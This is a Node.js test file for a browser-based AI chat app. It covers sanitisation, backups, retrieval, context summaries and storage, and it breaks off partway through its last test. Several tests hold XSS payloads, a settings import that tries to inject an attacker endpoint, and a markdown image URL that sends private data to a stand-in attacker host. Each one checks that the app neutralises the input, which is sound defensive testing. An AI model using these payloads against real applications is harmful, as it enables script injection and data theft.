const test = require('node:test');
const assert = require('node:assert/strict');
const acorn = require('acorn');
const { createApp, html, scripts } = require('./app.cjs');
const normalize = value => JSON.parse(JSON.stringify(value));

test('every inline script parses and PDF loads use the safe, version-matched adapter', () => {
  scripts.forEach(script => acorn.parse(script, { ecmaVersion: 'latest' }));
  assert(!html.includes('pdfjsLib.getDocument'));
  assert(html.includes('isEvalSupported: false'));
  assert(html.includes('pdfjs-dist@6.4.299'));
  assert(html.includes('dompurify@3.4.17'));
  assert(!html.includes('user-scalable=no'));
});

test('crafted filenames and progress labels remain inert plain text', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  app.run('pendingAttachments = [{type:"txt", fileName:"<img src=x onerror=alert(1)>.txt"}]; showMultiAttachmentPreview();');
  const preview = app.document.getElementById('attachmentPreview');
  assert.equal(preview.querySelector('img'), null);
  assert(preview.textContent.includes('<img src=x onerror=alert(1)>.txt'));
  app.run('showPendingAttachmentPreview({type:"pdf",fileName:"<svg onload=alert(1)>.pdf"}); setProcessingLabel(document.getElementById("messageHistory"), "Reading <img onerror=alert(1)>");');
  assert.equal(preview.querySelector('svg'), null);
  assert.equal(app.document.getElementById('messageHistory').querySelector('img'), null);
  assert.equal(app.run('safeExternalUrl("javascript:alert(1)")'), '');
  assert.equal(app.run('safeExternalUrl("https://example.com/source")'), 'https://example.com/source');
});

test('chat model discovery rejects embedding-only models and restores a valid saved choice', async t => {
  const app = createApp(async url => {
    if (String(url).endsWith('/api/tags')) return Response.json({ models: [{ name: 'qwen3-embedding:0.6b' }, { name: 'unknown-encoder', capabilities: ['embedding'] }, { name: 'test-chat' }, { name: 'vision-chat', capabilities: ['completion', 'vision'] }] });
    if (String(url).endsWith('/api/show')) return Response.json({ capabilities: ['completion'] });
    return Response.json({ data: [] });
  });
  t.after(app.close); await app.boot();
  const options = [...app.document.getElementById('modelSelection').options].map(option => option.value);
  assert.deepEqual(options, ['test-chat', 'vision-chat']);
  app.window.localStorage.setItem('defaultModel', 'vision-chat');
  app.document.getElementById('modelSelection').innerHTML = '<option>Loading models...</option>';
  await app.run('fetchModels()');
  assert.equal(app.run('getModelSelection()'), 'vision-chat');
  app.window.localStorage.setItem('defaultModel', 'qwen3-embedding:0.6b');
  await app.run('fetchModels()');
  assert.notEqual(app.run('getModelSelection()'), 'qwen3-embedding:0.6b');
  assert.throws(() => app.run('assertModelSupportsImage("test-chat",{type:"image"})'), /does not support images/);
});

test('cloud cancellation prevents a late response from being saved in another thread', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  await app.run('setApiKey("perplexityApiKey","synthetic-test-key")');
  app.window.localStorage.setItem('autoTitle', 'false');
  let release, reached;
  const requestStarted = new Promise(resolve => { reached = resolve; });
  let signal;
  app.window.fetch = async (_url, options) => { signal = options.signal; reached(); return new Promise(resolve => { release = resolve; }); };
  app.document.getElementById('perplexitySearchCheckbox').checked = true;
  app.document.getElementById('userInput').value = 'A synthetic prompt in thread 1';
  const request = app.run('sendMessage()');
  await requestStarted;
  app.run('resetComposerForThreadChange(); currentThreadId=2;');
  assert(signal.aborted);
  await request;
  release(Response.json({ choices: [{ message: { content: 'A late reply' } }] }));
  await new Promise(resolve => setTimeout(resolve, 10));
  const snapshot = await app.run('readBackupSnapshot()');
  assert.equal(snapshot.messages.filter(message => message.role === 'assistant').length, 0);
  assert.equal(snapshot.messages[0].threadId, 1);
  assert.equal(app.document.getElementById('sendButton').disabled, false);
});

test('an old request cannot clear or unlock a newer request’s composer', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  await app.run('setApiKey("perplexityApiKey","synthetic-test-key")');
  let reached;
  const started = new Promise(resolve => { reached = resolve; });
  app.window.fetch = async () => { reached(); return new Promise(() => {}); };
  app.document.getElementById('perplexitySearchCheckbox').checked = true;
  app.document.getElementById('userInput').value = 'First request';
  const first = app.run('sendMessage()');
  await started;
  app.run('resetComposerForThreadChange(); currentThreadId=2; beginForegroundRequest("New request"); pendingAttachment={fileName:"new.txt"};');
  app.document.getElementById('sendButton').disabled = true;
  await first;
  assert.equal(app.document.getElementById('sendButton').disabled, true);
  assert.equal(app.run('pendingAttachment.fileName'), 'new.txt');
  app.run('resetComposerForThreadChange()');
});

test('whole-document synthesis carries findings from all 32 sections through reduction', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const batches = [];
  app.window.fetch = async (_url, options) => {
    const prompt = JSON.parse(options.body).messages[0].content;
    batches.push(prompt);
    const markers = [...new Set(prompt.match(/\[D\d+\]/g) || [])];
    return Response.json({ message: { content: markers.map(marker => marker + ' preserved fact').join(' ') } });
  };
  app.run(`mapDocumentChunks=async()=>{
    const document={id:1,name:"Review.txt"};
    const partials=Array.from({length:32},(_,index)=>({workspaceDocument:document,chunk:{lineStart:index*100+1,lineEnd:index*100+100},text:("[D"+(index+1)+"] important evidence ").repeat(80)}));
    partials.analysedSections=32;return partials;
  };`);
  const result = await app.run('prepareDocumentContext([{id:1,name:"Review.txt",chunks:[{text:"x".repeat(90000),lineStart:1,lineEnd:3200}]}], "Review every section", [], "test-chat", document.getElementById("messageHistory"), "whole")');
  assert.equal(result.mode, 'whole-document');
  assert.equal(result.citations.length, 32);
  assert.equal(result.coverage.analysed, 32);
  assert(result.coverage.reductionPasses > 0);
  for (let i = 1; i <= 32; i++) assert(result.block.includes('[D' + i + ']'), 'Missing section ' + i);
  assert(batches.length > 1);
  assert.equal(app.run('getAvailableDocumentTokens([{content:"x".repeat(70000)}])'), 0);
});

test('direct context includes every source; exhausted context fails clearly instead of overflowing', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  const result=await app.run('prepareDocumentContext([{id:1,name:"A.txt",chunks:[{text:"First fact",lineStart:1,lineEnd:1},{text:"Last fact",lineStart:2,lineEnd:2}]}],"Summarise",[],"test-chat",document.getElementById("messageHistory"))');
  assert.equal(result.mode,'direct');assert.equal(result.citations.length,2);assert(result.block.includes('Last fact'));
  await assert.rejects(app.run('prepareDocumentContext([{id:1,name:"A.txt",chunks:[{text:"Fact"}]}],"Question",[{content:"x".repeat(70000)}],"test-chat",document.getElementById("messageHistory"))'),/conversation fills/);
});

test('encrypted backup restores documents, cached embeddings, memories and citation identities', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  await app.run(`(async()=>{
    const payload={name:"Private.pdf",type:"pdf",size:100,fullText:"Confidential document fact",chunks:[{text:"Confidential document fact",page:1,lineStart:1,lineEnd:1}],tokenEstimate:7,embeddingModel:"test",embeddingVersion:1,chunkEmbeddings:["AQID"]};
    const encrypted=await encryptDocumentPayload(payload,1);
    await new Promise((resolve,reject)=>{const tx=db.transaction(["documents","messages"],"readwrite");tx.objectStore("documents").add({id:7,threadId:1,contentHash:"hash",createdAt:1,...encrypted});tx.objectStore("messages").add({threadId:1,role:"assistant",text:"Supported fact [D1]",type:"text",timestamp:2,citations:[{type:"document",documentId:7,location:"page 1",label:"[D1] Private.pdf · page 1"}]});tx.oncomplete=resolve;tx.onabort=()=>reject(tx.error);});
    await saveMemoryCandidate({fact:"Prefers concise answers",key:"user:style"},1,true);
    await setApiKey("perplexityApiKey","SECRET-KEY-MUST-NOT-EXPORT");
  })()`);
  const data=normalize(await app.run('buildWorkspaceBackup()'));
  assert(!JSON.stringify(data).includes('SECRET-KEY-MUST-NOT-EXPORT'));
  app.window.backupFixture=data;
  const encrypted=normalize(await app.run('encryptWorkspaceBackup(backupFixture,"correct horse test passphrase")'));
  assert(!JSON.stringify(encrypted).includes('Confidential'));
  app.window.envelopeFixture=encrypted;
  await assert.rejects(app.run('decryptWorkspaceBackup(envelopeFixture,"wrong password")'),/incorrect or the file is damaged/);
  const decrypted=normalize(await app.run('decryptWorkspaceBackup(envelopeFixture,"correct horse test passphrase")'));
  assert.deepEqual(decrypted,data);
  app.window.restoreFixture=decrypted;
  const counts=normalize(await app.run('restoreBackupData(restoreFixture)'));
  assert.equal(counts.documents,1);assert.equal(counts.memories,1);
  const snapshot=await app.run('readBackupSnapshot()');
  const imported=snapshot.messages.find(message=>message.threadId!==1);
  const document=snapshot.documents.find(record=>record.threadId===imported.threadId);
  assert.equal(imported.citations[0].documentId,document.id);
  assert.notEqual(document.id,7);
  app.window.documentFixture=document;
  const restoredDoc=normalize(await app.run('decryptDocumentRecord(documentFixture)'));
  assert.equal(restoredDoc.fullText,'Confidential document fact');
  assert.deepEqual(restoredDoc.chunkEmbeddings,['AQID']);
  const memories=await app.run('loadAllMemories({includeSuperseded:true})');
  assert(memories.some(memory=>memory.sourceThreadId===imported.threadId&&memory.fact==='Prefers concise answers'));
});

test('legacy chat imports validate references and ignore endpoint or credential injection', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  app.window.legacy={version:'2.0',threads:[{id:10,name:'Legacy',systemPrompt:'Helpful',created:1}],messages:[{threadId:10,role:'user',text:'Old conversation',timestamp:1}],settings:{theme:'dark',ollamaEndpoint:'https://attacker.invalid',perplexityApiKey:'injected',agentSearch:'true'}};
  await app.run('restoreBackupData(legacy)');
  assert.equal(app.window.localStorage.getItem('theme'),'dark');
  assert.equal(app.window.localStorage.getItem('ollamaEndpoint'),null);
  assert.equal(app.window.localStorage.getItem('perplexityApiKey'),null);
  const before=(await app.run('readBackupSnapshot()')).threads.length;
  app.window.invalid={...app.window.legacy,messages:[{threadId:99,role:'user',text:'Bad',timestamp:1}]};
  await assert.rejects(app.run('restoreBackupData(invalid)'),/Invalid backup/);
  assert.equal((await app.run('readBackupSnapshot()')).threads.length,before);
  // A synchronous structured-clone failure must roll back earlier queued writes as well.
  app.window.uncloneable={...app.window.legacy,threads:[{id:10,name:'Good'},{id:11,name:'Bad',created(){}}]};
  await assert.rejects(app.run('restoreBackupData(uncloneable)'));
  await new Promise(resolve=>setTimeout(resolve,5));
  assert.equal((await app.run('readBackupSnapshot()')).threads.length,before);
});

test('saved whole-document responses render their coverage and sources', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  const element=app.run('createMessageElement({id:1,role:"assistant",text:"Answer",type:"text",responseTime:"test · 1s",documentMode:"whole-document",documentCoverage:{analysed:32,total:32},citations:[]})');
  assert(element.textContent.includes('32/32 sections'));
});

test('accessible settings labels preserve API-key status badges and saving existing keys', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  await app.run('setApiKey("perplexityApiKey","synthetic-configured-key")');
  assert.doesNotThrow(()=>app.run('openSettings()'));
  assert(app.document.getElementById('perplexityKeyBadge'));
  assert.equal(app.document.getElementById('perplexityApiKeyInput').value,'••••••••');
  app.run('closeSettings()');
  assert.equal(app.run('getApiKey("perplexityApiKey")'),'synthetic-configured-key');
});

test('very long document lines are split without losing tail facts or line provenance', async t => {
  const app=createApp();t.after(app.close);await app.boot();
  app.window.longLine='Important data '.repeat(3000)+'THE FINAL IMPORTANT FACT';
  const chunks=normalize(app.run('chunkTextWithLines(longLine,2400,0)'));
  assert(chunks.length>10);
  assert(chunks.every(chunk=>chunk.text.length<=2400&&chunk.lineStart===1&&chunk.lineEnd===1));
  assert.equal(chunks.map(chunk=>chunk.text).join(''),app.window.longLine);
  assert(chunks.at(-1).text.includes('THE FINAL IMPORTANT FACT'));
});

// ---- Regression tests for the v2.3.1 defect fixes ----

test('PDF export sanitises message markup and escapes the thread name', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  app.window.exportFixture = [
    { role: 'assistant', type: 'text', text: 'Fine **text** <img src=x onerror="window.__pwned=1"><script>window.__pwned=2</script><a href="javascript:alert(1)">link</a>', timestamp: 1 },
    { role: 'user', type: 'image', imageData: 'javascript:alert(1)" onerror="window.__pwned=3', timestamp: 2 },
    { role: 'user', type: 'image', imageData: 'data:image/png;base64,iVBORw0KGgo=', timestamp: 3 }
  ];
  const output = app.run('buildThreadPrintHtml("</title><script>window.__pwned=4</script><img src=x onerror=alert(1)>", exportFixture)');
  const { JSDOM } = require('jsdom');
  const printed = new JSDOM(output).window.document;
  assert.equal(printed.querySelectorAll('script').length, 1, 'only the print trigger script may remain');
  assert.equal(printed.querySelector('script').textContent.trim(), 'window.onload = () => { window.print(); }');
  assert.equal(printed.querySelectorAll('[onerror],[onload],[onclick]').length, 0);
  assert(![...printed.querySelectorAll('a')].some(link => /^javascript:/i.test(link.getAttribute('href') || '')));
  assert.equal(printed.querySelectorAll('img[src^="data:image/png"]').length, 1);
  assert(![...printed.querySelectorAll('img')].some(img => /^javascript:/i.test(img.getAttribute('src') || '')));
  assert(printed.querySelector('h1').textContent.includes('</title><script>'));
  assert(printed.querySelector('strong'), 'ordinary Markdown still renders');
});

test('dead code, the no-op isolation tag and the URL-borne Gemini key are gone', () => {
  for (const gone of ['coi-serviceworker', 'pdfPagesPerChunkInput', 'shouldPassAttachmentRaw', 'processAttachmentInChunks', 'callSummarizationAPI', 'generateContent?key=']) assert(!html.includes(gone), gone);
  assert(html.includes('"x-goog-api-key": geminiApiKey'));
});

test('utility calls keep the chat context size so Ollama does not reload the model', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const context of ['8192', '16384', '32768']) {
    app.run(`setModelContext("${context}")`);
    assert.equal(app.run('getOllamaOptions("utility").num_ctx'), Number(context));
    assert.equal(app.run('getOllamaOptions("utility").num_ctx'), app.run('getOllamaOptions().num_ctx'));
  }
});

test('the conversation summary is cached on the thread and only extended in batches', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const calls = [];
  app.window.fetch = async (_url, options) => {
    const body = JSON.parse(options.body);
    calls.push(body);
    return Response.json({ message: { content: '<think>hidden</think>Summary v' + calls.length } });
  };
  const add = (count, start) => app.run(`(async()=>{for(let i=0;i<${count};i++){await saveMessage({role:i%2?"assistant":"user",text:"Message number "+(${start}+i),type:"text",timestamp:${start}+i+1},1);}})()`);
  const build = () => app.run('buildContextWithSummary(1, 10, "System prompt", "test-chat", document.getElementById("messageHistory"))').then(normalize);
  await add(31, 0);
  const first = await build();
  assert.equal(calls.length, 1, 'first build summarises once');
  assert.equal(calls[0].options.num_ctx, app.run('getOllamaOptions().num_ctx'));
  assert(calls[0].messages[0].content.includes('Message number 0') && calls[0].messages[0].content.includes('Message number 19'));
  assert(first[0].content.includes('Summary v1') && !first[0].content.includes('hidden'));
  assert.equal(first.length, 11);
  await add(2, 31);
  const second = await build();
  assert.equal(calls.length, 1, 'two more turns reuse the cached summary');
  assert.equal(second[0].content, first[0].content, 'the prompt prefix is unchanged');
  assert.equal(second.length, 13, 'aged-out turns stay verbatim until the next refresh');
  assert.equal(second[1].content, 'Message number 20');
  await add(6, 33);
  const third = await build();
  assert.equal(calls.length, 2, 'eight aged-out turns trigger one incremental refresh');
  assert(calls[1].messages[0].content.includes('Summary v1'), 'the refresh extends the previous summary');
  assert(!calls[1].messages[0].content.includes('Message number 5\n'), 'already-summarised turns are not re-sent');
  assert(third[0].content.includes('Summary v2'));
  assert.equal(third.length, 11);
  const stored = normalize(await app.run('getThreadRecord(1)'));
  assert.equal(stored.contextSummary.text, 'Summary v2');
  assert.equal(stored.contextSummary.covered.count, 28);
  // Deleting a summarised message invalidates the cache instead of reusing a stale summary.
  await app.run('new Promise(resolve=>{const tx=db.transaction(["messages"],"readwrite");tx.objectStore("messages").delete(3);tx.oncomplete=resolve;})');
  await build();
  assert.equal(calls.length, 3);
  assert(!calls[2].messages[0].content.includes('Summary v2'));
});

test('a long history is folded into the summary in batches rather than truncated', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const prompts = [];
  app.window.fetch = async (_url, options) => { prompts.push(JSON.parse(options.body).messages[0].content); return Response.json({ message: { content: 'Summary ' + prompts.length } }); };
  await app.run('(async()=>{for(let i=0;i<40;i++){await saveMessage({role:i%2?"assistant":"user",text:"FACT-"+i+" "+"detail ".repeat(250),type:"text",timestamp:i+1},1);}})()');
  await app.run('buildContextWithSummary(1, 10, "", "test-chat", document.getElementById("messageHistory"))');
  assert(prompts.length > 1);
  assert(prompts.every(prompt => prompt.length < 12000), 'each batch fits the utility prompt budget');
  for (let i = 0; i < 29; i++) assert(prompts.some(prompt => prompt.includes('FACT-' + i + ' ')), 'missing FACT-' + i);
});

test('Regenerate and Answer Now run the full Send pipeline', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  app.window.localStorage.setItem('useMemories', 'true');
  await app.run('saveMemoryCandidate({fact:"The user is called Jim and prefers metric units",key:"user:name"},1,true)');
  const calls = [];
  app.window.fetch = async (url, options) => {
    if (!String(url).endsWith('/api/chat')) return Response.json({ models: [], data: [] });
    calls.push(JSON.parse(options.body));
    return ndjsonResponse([{ message: { content: '<think>private reasoning</think>Answer ' + calls.length } }, { done: true }]);
  };
  app.document.getElementById('userInput').value = 'What units should I use, Jim asks?';
  await app.run('sendMessage()');
  assert.equal(calls.length, 1);
  app.document.getElementById('userInput').value = 'an unsent draft';
  let stored = (await app.run('readBackupSnapshot()')).messages;
  await app.run(`deleteMessageAndSubsequent(${stored.find(message => message.role === 'assistant').id})`);
  await app.run('regenerateResponse()');
  assert.equal(calls.length, 2);
  const regenerated = calls[1];
  const userTurns = regenerated.messages.filter(message => message.role === 'user');
  assert.equal(userTurns.length, 1);
  assert(userTurns[0].content.endsWith('== QUESTION ==\nWhat units should I use, Jim asks?'));
  assert(userTurns[0].content.includes('prefers metric units'), 'memories are included on regenerate, in the final turn');
  assert(!regenerated.messages.some(message => message.role === 'system' && message.content.includes('prefers metric units')), 'memories stay out of the reusable start of the prompt');
  assert.deepEqual(normalize(regenerated.messages), normalize(calls[0].messages), 'regenerate sends exactly what Send sent');
  stored = (await app.run('readBackupSnapshot()')).messages;
  assert.equal(stored.length, 2);
  const reply = stored.find(message => message.role === 'assistant');
  assert.equal(reply.text, 'Answer 2', 'think tags are stripped before saving');
  assert(reply.responseTime.endsWith('• regenerated'));
  assert.equal(app.document.getElementById('userInput').value, 'an unsent draft', 'a draft survives regeneration');
  assert.equal(app.document.getElementById('sendButton').disabled, false);
  // Answer Now keeps the clarification exchange and adds a direct-answer turn.
  await app.run('forceAnswerNow("What units should I use, Jim asks?", "test-chat", document.querySelector(".assistant-message"))');
  assert.equal(calls.length, 3);
  assert(calls[2].messages.at(-1).content.endsWith('== QUESTION ==\nPlease answer my original question directly without asking for further clarification: What units should I use, Jim asks?'));
  assert.equal(calls[2].messages.at(-2).content, 'Answer 2');
  stored = (await app.run('readBackupSnapshot()')).messages;
  assert.equal(stored.length, 3);
  assert(stored.at(-1).responseTime.endsWith('• direct answer'));
});

test('retrieval indexes small passages so facts in the middle of a section are found', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const filler = 'Routine quarterly administrative notes about office supplies and parking. ';
  app.window.sectionA = filler.repeat(40) + 'The okapi enclosure reopens in March after refurbishment. ' + filler.repeat(40);
  app.window.sectionB = filler.repeat(80);
  const passages = normalize(app.run('documentEmbeddingPassages({name:"Zoo.txt"},{text:sectionA})'));
  assert(passages.length >= 6);
  assert(passages.every(passage => passage.length <= 920 && passage.startsWith('Zoo.txt\n')));
  assert(passages.some(passage => passage.includes('okapi enclosure reopens in March')));
  // Synthetic embedder: one axis for the fact, one for everything else.
  app.run(`embedDocumentTexts = async texts => texts.map(text => { const v = new Array(384).fill(0); v[/okapi|giraffe relative/i.test(text) ? 0 : 1] = 1; return v; });
           persistDocumentEmbeddingCache = async () => {};`);
  app.window.docs = [{ id: 1, name: 'Zoo.txt', chunks: [{ text: app.window.sectionB, lineStart: 1, lineEnd: 1 }, { text: app.window.sectionA, lineStart: 2, lineEnd: 2 }, { text: app.window.sectionB + ' more', lineStart: 3, lineEnd: 3 }] }];
  const ranking = await app.run('rankDocumentChunksHybrid(docs, "When does the giraffe relative exhibit open again?", document.getElementById("messageHistory"))');
  assert.equal(ranking.method, 'hybrid');
  assert.equal(ranking.items[0].chunkIndex, 1, 'the section containing the fact ranks first with no shared keywords');
  assert(ranking.items[0].semanticScore > 0.9);
  assert.equal(app.run('docs[0].embeddingVersion'), 2);
  const stored = app.run('docs[0].chunkEmbeddings');
  assert.equal(stored.length, 3);
  assert.equal(app.run('storedPassageVectors(docs[0].chunkEmbeddings[1]).length'), passages.length);
  // A legacy single-vector cache entry is still readable.
  assert.equal(app.run('storedPassageVectors("AQID").length'), 1);
  assert(app.run('cosineStoredEmbeddings("AQID","AQID")') > 0.99);
});

test('the legacy 10240 chunk default is not used as the retrieval section size', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  assert.equal(app.window.localStorage.getItem('textChunkSize'), '5600');
  assert.equal(app.window.localStorage.getItem('pdfPagesPerChunk'), null);
});

test('capped utility calls skip model thinking, fall back on older servers, and failed summaries back off', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const bodies = [];
  let rejectThink = true, emptySummary = false;
  app.window.fetch = async (_url, options) => {
    const body = JSON.parse(options.body); bodies.push(body);
    if (body.think === false && rejectThink) return Response.json({ error: 'invalid think value' }, { status: 400 });
    return Response.json({ message: { content: emptySummary ? '' : 'A summary' } });
  };
  const call = body => app.run(`fetchOllamaChat({method:"POST",headers:{"Content-Type":"application/json"},body:${JSON.stringify(JSON.stringify(body))}}).then(r=>r.json())`);
  const capped = { model: 'test-chat', stream: false, messages: [{ role: 'user', content: 'x' }], options: { num_predict: 100 } };
  assert.equal((await call(capped)).message.content, 'A summary');
  assert.deepEqual(bodies.map(body => body.think), [false, undefined], 'retries without the field after a 400');
  bodies.length = 0; rejectThink = false;
  await call(capped);
  await call({ ...capped, stream: true });
  await call({ ...capped, options: {} });
  await call({ ...capped, tools: [{ type: 'function' }] });
  assert.deepEqual(bodies.map(body => body.think), [false, undefined, undefined, undefined], 'only capped non-streaming calls are changed');
  // A summary that keeps failing is not retried on every send.
  bodies.length = 0; emptySummary = true;
  await app.run('(async()=>{for(let i=0;i<14;i++){await saveMessage({role:i%2?"assistant":"user",text:"Turn "+i,type:"text",timestamp:i+1},1);}})()');
  const build = () => app.run('buildContextWithSummary(1, 4, "", "test-chat", document.getElementById("messageHistory"))').then(normalize);
  const first = await build();
  assert.equal(bodies.length, 1);
  assert.equal(first.length, 12, 'without a summary the most recent aged-out turns stay verbatim');
  await app.run('saveMessage({role:"user",text:"Turn 14",type:"text",timestamp:15},1)');
  await build();
  assert.equal(bodies.length, 1, 'no second attempt on the very next send');
});

// ---- Offline single file, integrity and storage durability (2.4.0) ----

test('the embedded libraries match the pinned packages and no core script comes from a CDN', () => {
  const vendor = require('../tools/vendor.cjs');
  assert.equal(vendor.render(html), html, 'index.html vendored block is out of date. Run: node tools/vendor.cjs');
  for (const name of ['jszip', 'marked', 'dompurify']) {
    const version = require(`../node_modules/${name}/package.json`).version;
    assert(html.includes(`<script data-vendor="${name}@${version}">`), name);
  }
  assert(html.includes('<script data-vendor="highlight.js@11.9.0">'));
  assert.equal([...html.matchAll(/<script[^>]*\ssrc=/g)].length, 0, 'no external script tags remain');
  assert(!/cdnjs\.cloudflare\.com/.test(html));
  assert(!/<link[^>]+font-awesome/i.test(html));
  const head = html.slice(html.indexOf(vendor.BEGIN), html.indexOf(vendor.END));
  // An embedded script must never contain a sequence that ends or escapes its element.
  for (const match of head.matchAll(/<script data-vendor="[^"]+">([\s\S]*?)<\/script>/g)) assert(!/<!--|<\/?script/i.test(match[1]));
  assert.equal([...head.matchAll(/<script data-vendor=/g)].length, 4);
  const pdf = vendor.pdfIntegrity();
  for (const [file, hash] of Object.entries(pdf)) assert(html.includes(`"${file}": "${hash}"`), file);
});

test('every icon class used by the page has an embedded icon', () => {
  const vendor = require('../tools/vendor.cjs');
  const start = html.indexOf(vendor.BEGIN), end = html.indexOf(vendor.END);
  const icons = vendor.usedIcons(html.slice(0, start) + html.slice(end));
  assert(icons.length > 30);
  for (const icon of icons) assert(html.includes(`.fa-${icon.style}.fa-${icon.name}{--fa-icon:url("data:image/svg+xml,`), `${icon.style} ${icon.name}`);
});

test('the content security policy blocks remote images, frames and unlisted script hosts', () => {
  const policy = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)[1];
  const directives = Object.fromEntries(policy.split(';').map(part => part.trim().split(/\s+/)).map(([name, ...values]) => [name, values]));
  assert.deepEqual(directives['default-src'], ["'none'"]);
  assert.deepEqual(directives['img-src'], ["'self'", 'data:', 'blob:']);
  // Remote code is only ever run after a hash check, from a blob URL, so no
  // script host is listed at all.
  assert.deepEqual(directives['script-src'].filter(value => value.startsWith('http')), []);
  assert(!directives['script-src'].includes("'unsafe-eval'"));
  for (const name of ['object-src', 'frame-src', 'base-uri', 'form-action']) assert.deepEqual(directives[name], ["'none'"], name);
  assert(html.indexOf('Content-Security-Policy') < html.indexOf('<script'), 'the policy precedes every script');
});

test('rendered remote images become links and links open outside the app', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const element = app.run('createMessageElement({id:9,role:"assistant",type:"text",text:"Look ![secret chart](https://attacker.example/x.png?d=PRIVATE) and [a link](https://example.com/page) and ![ok](data:image/png;base64,iVBORw0KGgo=)"})');
  assert.equal(element.querySelectorAll('img[src^="http"]').length, 0);
  assert.equal(element.querySelectorAll('img[src^="data:image/png"]').length, 1);
  const replaced = element.querySelector('a.remote-image-link');
  assert.equal(replaced.getAttribute('href'), 'https://attacker.example/x.png?d=PRIVATE');
  assert.equal(replaced.textContent, '[image: secret chart]');
  for (const link of element.querySelectorAll('a[href]')) {
    assert.equal(link.getAttribute('target'), '_blank');
    assert.equal(link.getAttribute('rel'), 'noopener noreferrer');
  }
});

function withStorage(app, overrides = {}) {
  const state = { persisted: false, grant: false, persistCalls: 0, usage: 5 * 1024 * 1024, quota: 1024 * 1024 * 1024, ...overrides };
  Object.defineProperty(app.window.navigator, 'storage', { configurable: true, value: {
    persisted: async () => state.persisted,
    persist: async () => { state.persistCalls++; if (state.grant) state.persisted = true; return state.persisted; },
    estimate: async () => ({ usage: state.usage, quota: state.quota })
  } });
  return state;
}
const settle = () => new Promise(resolve => setTimeout(resolve, 20));

test('persistent storage is requested after the first write, once, and a refusal is not repeated', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const state = withStorage(app);
  await app.run('refreshStorageStatus()');
  assert.equal(state.persistCalls, 0, 'nothing is requested before there is data');
  await app.run('saveMessage({role:"user",text:"Hello",type:"text",timestamp:1},1)');
  await settle();
  assert.equal(state.persistCalls, 1);
  await app.run('saveMessage({role:"assistant",text:"Hi",type:"text",timestamp:2},1)');
  await settle();
  assert.equal(state.persistCalls, 1, 'not asked again in the same session');
  assert(Number(app.window.localStorage.getItem('storagePersistDeclinedAt')) > 0);
  const status = normalize(await app.run('refreshStorageStatus()'));
  assert.equal(status.messages, 2);
  assert.equal(app.document.getElementById('storagePersistenceText').textContent.startsWith('Not protected'), true);
  assert.equal(app.document.getElementById('storagePersistButton').style.display, '');
  assert.equal(app.document.getElementById('storageUsageText').textContent, '5.0 MB of 1.0 GB available (0.5%)');
  assert.equal(app.document.getElementById('storageContentsText').textContent, '1 thread · 2 messages · 0 documents · 0 memories');
  assert.equal(app.document.getElementById('storageBackupText').textContent, 'Never');
  const notice = app.document.getElementById('storageNotice');
  assert.equal(notice.style.display, 'block');
  assert(notice.textContent.includes('never backed up'));
  // A new session inside the retry window stays quiet; the button and an install still work.
  app.run('storagePersistAttempted = false');
  await app.run('requestPersistentStorage()');
  assert.equal(state.persistCalls, 1);
  state.grant = true;
  assert.equal(await app.run('requestPersistentStorage({ retry: true })'), true);
  assert.equal(state.persistCalls, 2);
  assert.equal(app.window.localStorage.getItem('storagePersistDeclinedAt'), null);
  await app.run('refreshStorageStatus()');
  assert(app.document.getElementById('storagePersistenceText').textContent.startsWith('Protected'));
  assert.equal(app.document.getElementById('storagePersistButton').style.display, 'none');
  assert.equal(notice.style.display, 'none');
});

test('storage warnings reflect fullness and the last backup time', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const state = withStorage(app, { persisted: true, usage: 800, quota: 1000 });
  let status = normalize(await app.run('refreshStorageStatus()'));
  assert.equal(status.level, 'warning');
  assert.equal(app.document.getElementById('storageNotice').textContent, 'Storage is 80% full.');
  state.usage = 950;
  status = normalize(await app.run('refreshStorageStatus()'));
  assert.equal(status.level, 'danger');
  assert(app.document.getElementById('storageNotice').textContent.includes('may not be saved'));
  assert.equal(app.document.getElementById('storageMeter').getAttribute('aria-valuenow'), '95');
  app.window.localStorage.setItem('lastWorkspaceBackupAt', String(Date.UTC(2026, 0, 2)));
  await app.run('refreshStorageStatus()');
  assert.notEqual(app.document.getElementById('storageBackupText').textContent, 'Never');
  assert.equal(app.run('formatBytes(1536)'), '1.5 KB');
  assert.equal(app.run('formatBytes(0)'), '0 B');
});

test('a browser without the storage API degrades to a plain statement', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  Object.defineProperty(app.window.navigator, 'storage', { configurable: true, value: undefined });
  await app.run('saveMessage({role:"user",text:"Hello",type:"text",timestamp:1},1)');
  const status = normalize(await app.run('refreshStorageStatus()'));
  assert.equal(status.canPersist, false);
  assert(app.document.getElementById('storagePersistenceText').textContent.includes('cannot protect storage'));
  assert.equal(app.document.getElementById('storageUsageText').textContent, 'Not reported by this browser');
  assert.equal(app.document.getElementById('storagePersistButton').style.display, 'none');
});

test('a failed write is reported instead of being silently dropped', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const alerts = [];
  app.window.alert = message => alerts.push(message);
  app.run('alert = window.alert');
  // A record the database cannot store makes the write fail, as a full disk would.
  const id = await app.run('saveMessage({role:"user",text:"x",type:"text",timestamp(){}},1).catch(()=>null)');
  assert.equal(id ?? null, null);
  app.run('reportStorageWriteError(Object.assign(new Error("full"),{name:"QuotaExceededError"}),"message")');
  await settle();
